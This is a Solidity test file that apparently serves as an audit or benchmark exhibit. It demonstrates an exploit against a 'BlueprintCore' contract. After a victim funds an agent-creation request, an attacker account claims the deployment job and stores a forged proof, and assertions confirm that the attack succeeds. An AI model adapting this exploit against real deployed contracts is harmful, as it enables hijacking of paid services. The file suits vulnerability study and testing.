// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9016_L11_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);
    bytes32 constant PROJ = keccak256("l11-project");
    string constant PROPOSAL = "base64proposal";
    string constant URL = "https://example.com";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        vm.prank(VICTIM);
        bytes32 requestID = blueprint.createAgentWithToken(PROJ, PROPOSAL, address(0), URL, address(mockToken));

        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(PROJ, requestID);
        blueprint.submitProofOfDeployment(PROJ, requestID, "forged-proof");
        vm.stopPrank();

        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, ATTACKER, "attacker did not become worker");
        assertEq(uint256(st), 5, "status not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(requestID), "forged-proof", "proof not stored");
    }
}
